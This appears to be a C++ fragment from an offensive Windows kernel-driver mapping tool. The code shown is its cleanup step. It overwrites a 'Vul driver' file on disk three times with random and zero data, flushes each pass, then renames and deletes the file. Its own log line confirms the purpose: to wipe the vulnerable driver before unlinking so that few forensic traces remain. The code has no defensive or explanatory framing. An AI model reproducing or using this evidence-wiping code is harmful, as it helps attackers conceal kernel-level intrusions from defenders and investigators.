    HANDLE hFile = CreateFileW(driver_path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                               FILE_FLAG_WRITE_THROUGH | FILE_FLAG_NO_BUFFERING, nullptr);
    if (hFile == INVALID_HANDLE_VALUE)
        hFile = CreateFileW(driver_path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                            FILE_FLAG_WRITE_THROUGH, nullptr);

    if (hFile != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER fileSize{};
        if (GetFileSizeEx(hFile, &fileSize)) {
            SIZE_T overwriteLen = (SIZE_T)fileSize.QuadPart + 4096;
            overwriteLen = (overwriteLen + 511) & ~511ull;
            void* randomData = VirtualAlloc(nullptr, overwriteLen, MEM_COMMIT, PAGE_READWRITE);
            if (randomData) {
                DWORD written = 0;
                for (size_t i = 0; i < overwriteLen; i++) ((BYTE*)randomData)[i] = (BYTE)(rand() % 256);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                memset(randomData, 0, overwriteLen);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                for (size_t i = 0; i < overwriteLen; i++) ((BYTE*)randomData)[i] = (BYTE)(rand() % 256);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                VirtualFree(randomData, 0, MEM_RELEASE);
            }
        }
        CloseHandle(hFile);
        kdmLog(L"[+] Vul driver overwritten (3-pass) before unlink");
    }

    std::wstring tempName = driver_path + L".tmp";
    MoveFileW(driver_path.c_str(), tempName.c_str());
    if (!DeleteFileW(tempName.c_str())) _wremove(tempName.c_str());

    cachedFinalPath.clear();
    return NT_SUCCESS(stopStatus);
}

}
